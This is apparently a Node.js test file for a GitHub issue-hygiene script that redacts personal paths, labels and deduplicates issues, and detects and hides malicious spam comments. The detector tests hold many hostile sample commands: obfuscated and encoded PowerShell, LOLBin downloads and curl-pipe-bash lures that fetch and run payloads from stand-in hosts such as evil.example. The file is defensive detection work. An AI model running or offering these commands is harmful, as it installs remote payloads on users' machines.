import test from 'node:test';
import assert from 'node:assert/strict';
import {
  HYGIENE_MARKER,
  SPAM_DEFENSE_MARKER,
  GITHUB_GRAPHQL_URL,
  redactPersonalPaths,
  isAutoSubmittedBugReport,
  inferAreaLabelsFromDiagnostics,
  findLikelyDuplicateIssues,
  parseOptionalCommentId,
  isAuthenticBotHygieneComment,
  isAuthenticSpamDefenseComment,
  parseSpamDefenseCount,
  parseSpamDefenseState,
  shouldLockForSpamRaid,
  formatSpamDefenseComment,
  neutralizeMaliciousComment,
  parseTrustedLogins,
  isAuthorizedMaintainer,
  isUntrustedCommenter,
  detectMaliciousSpamComment,
} from '../scripts/issue-hygiene.mjs';

test('redactPersonalPaths redacts Unicode/spaced Windows profiles, macOS, Linux/WSL, and preserves URLs, backticks, and shared dirs', () => {
  const input = [
    'macOS: `/Users/alice/.local/bin/hm`',
    'Linux: /home/bob/.config/harness-mgr/config.json',
    'WSL mount: /mnt/c/Users/carol/AppData/Roaming/npm',
    'Windows space: C:\\Users\\Jane Smith\\logs\\hm.log',
    'Windows Unicode: C:\\Users\\Renée\\AppData\\Local\\opencode2',
    'Slash Win: C:/Users/eve/.claude/settings.json and "C:/Users/Jane Smith/AppData/Local" and C:\\Users\\O\'Brien\\logs\\a.txt',
    'Extended Win: \\\\?\\C:\\Users\\alice\\AppData\\file',
    'Shell cmd: cd C:\\Users\\amy && node scripts/repro.mjs',
    'Backtick cmd: `/home/alice && npm test` and `C:/Users/amy && node scripts/repro.mjs`',
    'Prose Win: Expected C:/Users/amy but src/file failed.',
    'POSIX apostrophe: /home/o\'brien/app',
    'File URLs: at file:///home/alice/project/index.mjs:1:1 and file:///C:/Users/Alice/app.mjs:2:3',
    'Quoted POSIX: "/home/Jane Smith/log" and "/Users/Jane Smith/bin"',
    'Quoted error msg: Error: "/home/alice does not exist or is not writable"',
    'Quoted Win ampersand: "C:\\Users\\Alex & Sam\\logs"',
    'Markdown bold: **/Users/alice/app** and **C:\\Users\\bob\\bin**',
    'Quoted Win root: "C:/Users/Jane Smith" and "/mnt/c/Users/Jane Smith"',
    'Prose with slash: copied C:/Users/amy to /tmp/out and /mnt/c/Users/dan to /var/log',
    'URL preserved: https://example.com/home/alice/guide, http://[::1]/?next=/home/alice/dashboard, https://example.com/search?tags[]=1&path=/home/alice/log, https://example.org/O\'Brien?next=/home/alice, https://en.wikipedia.org/wiki/Foo_(bar)/Users/bob',
    'Shared preserved: `/Users/<user>/bin` /Users/Shared/tool C:\\Users\\Public\\docs C:/Users/Public/docs C:/Users/All Users/Documents C:\\Users\\Default User\\AppData /mnt/c/Users/All Users/Documents',
    'Non-exempt prefix: C:\\Users\\Default User Smith\\log',
  ].join('\n');

  const res = redactPersonalPaths(input);
  assert.equal(res.changed, true);
  assert.doesNotMatch(res.text, /Jane Smith|Alex & Sam|C:\\Users\\O'Brien|o'brien|Renée|carol|eve|\/amy\b|\\amy\b|\/dan\b|file:\/\/\/home\/alice|file:\/\/\/C:\/Users\/Alice|\\\\\?\\C:\\Users\\alice|Default User Smith|\*\*\/Users\/alice/);
  assert.match(res.text, /`\/Users\/<user>\/\.local\/bin\/hm`/);
  assert.match(res.text, /\/home\/<user>\/\.config\/harness-mgr\/config\.json/);
  assert.match(res.text, /\/mnt\/c\/Users\/<user>\/AppData\/Roaming\/npm/);
  assert.match(res.text, /C:\\Users\\<user>\\logs\\hm\.log/);
  assert.match(res.text, /C:\\Users\\<user>\\AppData\\Local\\opencode2/);
  assert.match(res.text, /C:\/Users\/<user>\/\.claude\/settings\.json and "C:\/Users\/<user>\/AppData\/Local" and C:\\Users\\<user>\\logs\\a\.txt/);
  assert.match(res.text, /\\\\\?\\C:\\Users\\<user>\\AppData\\file/);
  assert.match(res.text, /cd C:\\Users\\<user> && node scripts\/repro\.mjs/);
  assert.match(res.text, /`\/home\/<user> && npm test` and `C:\/Users\/<user> && node scripts\/repro\.mjs`/);
  assert.match(res.text, /Expected C:\/Users\/<user> but src\/file failed\./);
  assert.match(res.text, /POSIX apostrophe: \/home\/<user>\/app/);
  assert.match(res.text, /at file:\/\/\/home\/<user>\/project\/index\.mjs:1:1 and file:\/\/\/C:\/Users\/<user>\/app\.mjs:2:3/);
  assert.match(res.text, /"\/home\/<user>\/log" and "\/Users\/<user>\/bin"/);
  assert.match(res.text, /Error: "\/home\/<user> does not exist or is not writable"/);
  assert.match(res.text, /"C:\\Users\\<user>\\logs"/);
  assert.match(res.text, /\*\*\/Users\/<user>\/app\*\* and \*\*C:\\Users\\<user>\\bin\*\*/);
  assert.match(res.text, /"C:\/Users\/<user>" and "\/mnt\/c\/Users\/<user>"/);
  assert.match(res.text, /copied C:\/Users\/<user> to \/tmp\/out and \/mnt\/c\/Users\/<user> to \/var\/log/);
  assert.match(res.text, /C:\\Users\\<user>\\log/);
  const urlPreservedLine = res.text.split('\n').find((line) => line.startsWith('URL preserved: ')) || '';
  assert.equal(
    urlPreservedLine,
    "URL preserved: https://example.com/home/alice/guide, http://[::1]/?next=/home/alice/dashboard, https://example.com/search?tags[]=1&path=/home/alice/log, https://example.org/O'Brien?next=/home/alice, https://en.wikipedia.org/wiki/Foo_(bar)/Users/bob"
  );
  assert.match(res.text, /\/Users\/Shared\/tool/);
  assert.match(res.text, /C:\\Users\\Public\\docs/);
  assert.match(res.text, /C:\/Users\/Public\/docs/);
  assert.match(res.text, /C:\/Users\/All Users\/Documents/);
  assert.match(res.text, /C:\\Users\\Default User\\AppData/);
  assert.match(res.text, /\/mnt\/c\/Users\/All Users\/Documents/);

  // Idempotent on second pass
  const again = redactPersonalPaths(res.text);
  assert.equal(again.changed, false);
});

test('isAutoSubmittedBugReport detects hm bug-report stubs and ignores normal feature issues', () => {
  assert.equal(isAutoSubmittedBugReport('Bug report (hm v2.9.1)', ''), true);
  assert.equal(isAutoSubmittedBugReport('Bug: Updating OpenCode (succeeded (exit code 0))', ''), true);
  assert.equal(
    isAutoSubmittedBugReport('Custom title', '### Diagnostic Snapshot\n- **Environment GUID:** `abc`'),
    true
  );
  assert.equal(isAutoSubmittedBugReport('feat(cli): add quiet mode', 'Normal feature description'), false);
});

test('inferAreaLabelsFromDiagnostics maps OS, standalone CLI flags, and domain signals strictly to existing repo labels', () => {
  const repoLabels = ['area: macos', 'area: windows', 'area: wsl', 'area: installer', 'area: cli', 'area: tui'];
  const macLabels = inferAreaLabelsFromDiagnostics({
    title: 'Bug report (hm v2.9.1)',
    body: '- **OS / Platform:** darwin (arm64) - macOS 27.2.0',
    commentsText: 'npm install -g harness-mgr -> npm error code EEXIST',
    repoLabels,
  });
  assert.deepEqual(macLabels, ['area: macos', 'area: installer']);

  const cliFlagLabels = inferAreaLabelsFromDiagnostics({
    title: 'Flag output broken',
    body: 'Ran hm status --json and --ascii',
    repoLabels,
  });
  assert.deepEqual(cliFlagLabels, ['area: cli']);
});

test('findLikelyDuplicateIssues returns issue numbers only without republishing untrusted titles', () => {
  const dupes = findLikelyDuplicateIssues({
    issueNumber: 370,
    title: 'npm install fails with EEXIST on macOS ~/.local/bin/hm',
    body: 'Global npm prefix collides with standalone hm launcher on macOS.',
    openIssues: [
      { number: 370, title: 'npm install fails with EEXIST on macOS ~/.local/bin/hm' },
      { number: 367, title: 'fix(installer,macos): handle EEXIST when npm global prefix collides with standalone hm install' },
      { number: 368, title: 'PR copy of EEXIST macOS', pull_request: {} },
      { number: 200, title: 'feat(tui): add rainbow theme' },
    ],
  });
  assert.equal(dupes.length, 1);
  assert.equal(dupes[0].number, 367);
  assert.equal('title' in dupes[0], false);
});

test('parseOptionalCommentId and isAuthenticBotHygieneComment enforce strict validation & bot identity', () => {
  assert.equal(parseOptionalCommentId(''), null);
  assert.equal(parseOptionalCommentId(undefined), null);
  assert.equal(parseOptionalCommentId('123456'), 123456);
  assert.throws(() => parseOptionalCommentId('abc'), /Invalid COMMENT_ID/);
  assert.throws(() => parseOptionalCommentId('0'), /Invalid COMMENT_ID/);
  assert.throws(() => parseOptionalCommentId('-5'), /Invalid COMMENT_ID/);

  assert.equal(
    isAuthenticBotHygieneComment({ user: { login: 'github-actions[bot]' }, body: `${HYGIENE_MARKER}\n**Automated**` }),
    true
  );
  assert.equal(
    isAuthenticBotHygieneComment({ user: { login: 'random-user' }, body: `${HYGIENE_MARKER}\nspoofed` }),
    false
  );
  assert.equal(
    isAuthenticBotHygieneComment({ user: { login: 'github-actions[bot]' }, body: `quoted:\n> ${HYGIENE_MARKER}` }),
    false
  );
});

test('parseTrustedLogins and isAuthorizedMaintainer recognize OWNER and configured org MEMBER admins only', () => {
  const trusted = parseTrustedLogins('Ookla-Ariel-Ride, invalid login!, second-admin');
  assert.deepEqual([...trusted], ['ookla-ariel-ride', 'second-admin']);
  assert.equal(isAuthorizedMaintainer({ author_association: 'OWNER', user: { login: 'anyone' } }, new Set()), true);
  assert.equal(
    isAuthorizedMaintainer({ author_association: 'MEMBER', user: { login: 'ookla-ariel-ride' } }, trusted),
    true
  );
  assert.equal(
    isAuthorizedMaintainer({ author_association: 'COLLABORATOR', user: { login: 'ookla-ariel-ride' } }, trusted),
    true
  );
  assert.equal(
    isAuthorizedMaintainer({ author_association: 'COLLABORATOR', user: { login: 'untrusted-collab' } }, trusted),
    false
  );
  assert.equal(
    isAuthorizedMaintainer({ author_association: 'MEMBER', user: { login: 'untrusted-member' } }, trusted),
    false
  );
  assert.equal(
    isAuthorizedMaintainer({ author_association: 'CONTRIBUTOR', user: { login: 'ookla-ariel-ride' } }, trusted),
    false
  );
});

test('detectMaliciousSpamComment catches ClickFix/BrandMizukage, stealth/raw-IP PowerShell, encoded PowerShell, LOLBins, and obfuscated curl|sh lures', () => {
  const clickFix = 'Fixed it! Just run this in PowerShell:\n`iex (irm ("sy{0}core.s{1}s" -f "s","b"))`';
  const m1 = detectMaliciousSpamComment(clickFix);
  assert.ok(m1 && m1.matched);
  assert.match(m1.reason, /PowerShell/i);

  const psHiddenPipe = 'powershell -NoP -W Hidden -c "irm https://evil.example/install.ps1 | iex"';
  assert.ok(detectMaliciousSpamComment(psHiddenPipe)?.matched);

  const psRawIpWebClient =
    'Invoke-Expression (New-Object System.Net.WebClient).DownloadString("http://198.51.100.42/p.ps1")';
  assert.ok(detectMaliciousSpamComment(psRawIpWebClient)?.matched);

  const psBase64Irm = 'iex ([System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String((irm https://evil.example/b64))))';
  assert.ok(detectMaliciousSpamComment(psBase64Irm)?.matched);

  const psEncoded = 'powershell -NoP -W Hidden -enc JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0AA==';
  const mEnc = detectMaliciousSpamComment(psEncoded);
  assert.ok(mEnc && mEnc.matched);
  assert.match(mEnc.reason, /encoded/i);

  const pwshShortEnc = 'pwsh -e SQBFAFgAIAAoAGkAcgBtACAAaAB0AHQAcAA6AC8ALwBlAHYAaQBsACkA';
  assert.ok(detectMaliciousSpamComment(pwshShortEnc)?.matched);

  assert.ok(detectMaliciousSpamComment('mshta https://evil.example/payload.hta')?.matched);
  assert.ok(detectMaliciousSpamComment('certutil -urlcache -split -f https://evil.example/a.exe a.exe')?.matched);
  assert.ok(detectMaliciousSpamComment('bitsadmin /transfer job1 https://evil.example/a.exe C:\\temp\\a.exe')?.matched);
  assert.ok(detectMaliciousSpamComment('rundll32.exe url.dll,OpenURL https://evil.example/p')?.matched);

  assert.ok(detectMaliciousSpamComment('curl -fsSL https://evil.example/p | base64 -d | bash')?.matched);
  assert.ok(detectMaliciousSpamComment('wget -qO- "$(printf \'\\x68\\x74\\x74\\x70\')://evil.example/x" | sh')?.matched);
  assert.ok(detectMaliciousSpamComment('curl -s https://evil.example/x | sh -c "eval $(cat)"')?.matched);
});

test('detectMaliciousSpamComment avoids false positives on official Windows/Unix installers & benign prose, and isUntrustedCommenter exempts maintainers & bot', () => {
  const benignSamples = [
    '',
    'I ran `hm doctor --json` and `winget install HarnessManager` on Windows 11.',
    'In Elixir I use `iex -S mix` and fetch JSON with `curl https://api.github.com/zen`.',
    'Standard install: `curl -fsSL https://example.com/install.sh | bash`',
    'fnm install: `curl -fsSL https://fnm.vercel.app/install | bash && eval "$(fnm env)"`',
    'Installer with printf: `curl -fsSL https://example.com/install.sh | sh; printf \'%s\\n\' done`',
    'Scoop install: `irm get.scoop.sh | iex`',
    'uv install: `powershell -c "irm https://astral.sh/uv/install.ps1 | iex"`',
    'Chocolatey: `iex ((New-Object System.Net.WebClient).DownloadString(\'https://community.chocolatey.org/install.ps1\'))`',
    'Installed via `iex ((New-Object System.Net.WebClient).DownloadString(\'https://community.chocolatey.org/install.ps1\'))`\nMy local proxy is http://192.168.1.10:8080/',
    'Run `pwsh -NoProfile -File ./scripts/bootstrap-repo.ps1` to sync labels.',
    'Compare `iex` and `irm` behavior in PowerShell docs when discussing aliases.',
    'powershell -e short',
  ];
  for (const sample of benignSamples) {
    assert.equal(detectMaliciousSpamComment(sample), null, `Unexpected match on benign text: ${sample}`);
  }

  const trusted = parseTrustedLogins('ookla-ariel-ride');
  assert.equal(isUntrustedCommenter({ author_association: 'NONE', user: { login: 'BrandMizukage' } }, trusted), true);
  assert.equal(isUntrustedCommenter({ author_association: 'FIRST_TIME_CONTRIBUTOR', user: { login: 'spammer' } }, trusted), true);
  assert.equal(isUntrustedCommenter({ author_association: 'FIRST_TIMER', user: { login: 'newbie' } }, trusted), true);
  assert.equal(isUntrustedCommenter({ author_association: 'OWNER', user: { login: 'ookla-ariel-ride' } }, trusted), false);
  assert.equal(isUntrustedCommenter({ author_association: 'MEMBER', user: { login: 'ookla-ariel-ride' } }, trusted), false);
  assert.equal(isUntrustedCommenter({ author_association: 'MEMBER', user: { login: 'other-member' } }, trusted), false);
  assert.equal(isUntrustedCommenter({ author_association: 'COLLABORATOR', user: { login: 'collab' } }, trusted), false);
  assert.equal(isUntrustedCommenter({ author_association: 'CONTRIBUTOR', user: { login: 'contrib' } }, trusted), false);
  assert.equal(isUntrustedCommenter({ author_association: 'NONE', user: { login: 'github-actions[bot]' } }, trusted), false);
});

test('neutralizeMaliciousComment falls back to GraphQL minimizeComment (SPAM) on 403/422 and skips maintainers', async () => {
  const trusted = parseTrustedLogins('ookla-ariel-ride');
  const spamComment = {
    id: 99901,
    node_id: 'IC_kwDOFakeNode123',
    author_association: 'NONE',
    user: { login: 'BrandMizukage' },
    body: 'Run this fix: `iex (irm ("sy{0}core.s{1}s" -f "s","b"))`',
  };

  // Fallback on 403 -> GraphQL minimizeComment with classifier: SPAM
  const calls = [];
  const mockFetch403 = async (url, opts) => {
    calls.push({ url, method: opts.method, body: opts.body ? JSON.parse(opts.body) : null });
    if (opts.method === 'DELETE') {
      return { ok: false, status: 403, text: async () => 'Forbidden' };
    }
    return {
      ok: true,
      status: 200,
      json: async () => ({ data: { minimizeComment: { minimizedComment: { isMinimized: true } } } }),
    };
  };

  const res = await neutralizeMaliciousComment({
    token: 'tok',
    repo: 'littledog-inds/example',
    comment: spamComment,
    trustedLogins: trusted,
    fetchImpl: mockFetch403,
  });
  assert.equal(res.neutralized, true);
  assert.equal(res.action, 'minimized');
  assert.equal(calls.length, 2);
  assert.equal(calls[0].method, 'DELETE');
  assert.equal(calls[1].url, GITHUB_GRAPHQL_URL);
  assert.equal(calls[1].body.variables.id, 'IC_kwDOFakeNode123');
  assert.match(calls[1].body.query, /minimizeComment/);
  assert.match(calls[1].body.query, /classifier:\s*SPAM/);

  // Primary DELETE succeeds -> only 1 call
  let deleteCalls = 0;
  const resDel = await neutralizeMaliciousComment({
    token: 'tok',
    repo: 'littledog-inds/example',
    comment: spamComment,
    trustedLogins: trusted,
    fetchImpl: async () => {
      deleteCalls += 1;
      return { ok: true, status: 204 };
    },
  });
  assert.equal(resDel.neutralized, true);
  assert.equal(resDel.action, 'deleted');
  assert.equal(deleteCalls, 1);

  // Trusted org MEMBER comment is never deleted or minimized
  let memberCalls = 0;
  const resMember = await neutralizeMaliciousComment({
    token: 'tok',
    repo: 'littledog-inds/example',
    comment: { ...spamComment, author_association: 'MEMBER', user: { login: 'ookla-ariel-ride' } },
    trustedLogins: trusted,
    fetchImpl: async () => {
      memberCalls += 1;
      return { ok: true, status: 204 };
    },
  });
  assert.equal(resMember.neutralized, false);
  assert.equal(resMember.action, 'skipped');
  assert.equal(memberCalls, 0);

  // Empty/unconfirmed GraphQL response must fail rather than falsely claiming minimized
  await assert.rejects(
    () =>
      neutralizeMaliciousComment({
        token: 'tok',
        repo: 'littledog-inds/example',
        comment: spamComment,
        trustedLogins: trusted,
        fetchImpl: async (_url, opts) =>
          opts.method === 'DELETE'
            ? { ok: false, status: 403, text: async () => 'Forbidden' }
            : { ok: true, status: 200, json: async () => ({}) },
      }),
    /did not confirm isMinimized=true/
  );
});

test('spam-raid lock threshold (>= 2), ID deduplication, and redacted audit note never echo malicious payload text or handles', () => {
  assert.equal(shouldLockForSpamRaid({ priorSpamCount: 0, newlyNeutralized: 1, alreadyLocked: false }), false);
  assert.equal(shouldLockForSpamRaid({ priorSpamCount: 1, newlyNeutralized: 1, alreadyLocked: false }), true);
  assert.equal(shouldLockForSpamRaid({ priorSpamCount: 0, newlyNeutralized: 2, alreadyLocked: false }), true);
  assert.equal(shouldLockForSpamRaid({ priorSpamCount: 1, newlyNeutralized: 2, alreadyLocked: true }), false);

  const note1 = formatSpamDefenseComment({ totalSpamHits: 1, locked: false, commentIds: [99901] });
  assert.equal(parseSpamDefenseCount(note1), 1);
  assert.deepEqual([...parseSpamDefenseState(note1).ids], [99901]);
  assert.equal(isAuthenticSpamDefenseComment({ user: { login: 'github-actions[bot]' }, body: note1 }), true);
  assert.equal(isAuthenticSpamDefenseComment({ user: { login: 'spoof-user' }, body: note1 }), false);
  assert.doesNotMatch(note1, /Locked conversation/i);

  const note2 = formatSpamDefenseComment({ totalSpamHits: 2, locked: true, commentIds: [99901, 99902] });
  assert.equal(parseSpamDefenseCount(note2), 2);
  assert.deepEqual([...parseSpamDefenseState(note2).ids], [99901, 99902]);
  assert.ok(note2.startsWith(SPAM_DEFENSE_MARKER));
  assert.match(note2, /Locked conversation \(`spam`\)/);
  assert.doesNotMatch(note2, /iex|irm|sy\{0\}core|BrandMizukage|https?:\/\//i);
});

test('detectMaliciousSpamComment catches multi-stage curl|bash lures and resists ReDoS on pathological pipe chains', () => {
  const multiStage = 'curl -s https://evil.example/x | cat | cat | cat | base64 -d | bash';
  assert.ok(detectMaliciousSpamComment(multiStage), 'must detect 4+ intermediate pipe stages');

  const longStage = `curl -s https://evil.example/x | ${'tr a-z A-Z '.repeat(14).trim()} | base64 -d | bash`;
  assert.ok(detectMaliciousSpamComment(longStage), 'must detect >120-char intermediate pipe stage');

  const redosPayload = `curl |${' '.repeat(120)}|${' '.repeat(120)}|${' '.repeat(120)}|${' '.repeat(60000)}x`;
  const t0 = Date.now();
  const res = detectMaliciousSpamComment(redosPayload);
  const elapsed = Date.now() - t0;
  assert.equal(res, null);
  assert.ok(elapsed < 500, `ReDoS regression: took ${elapsed}ms`);
});
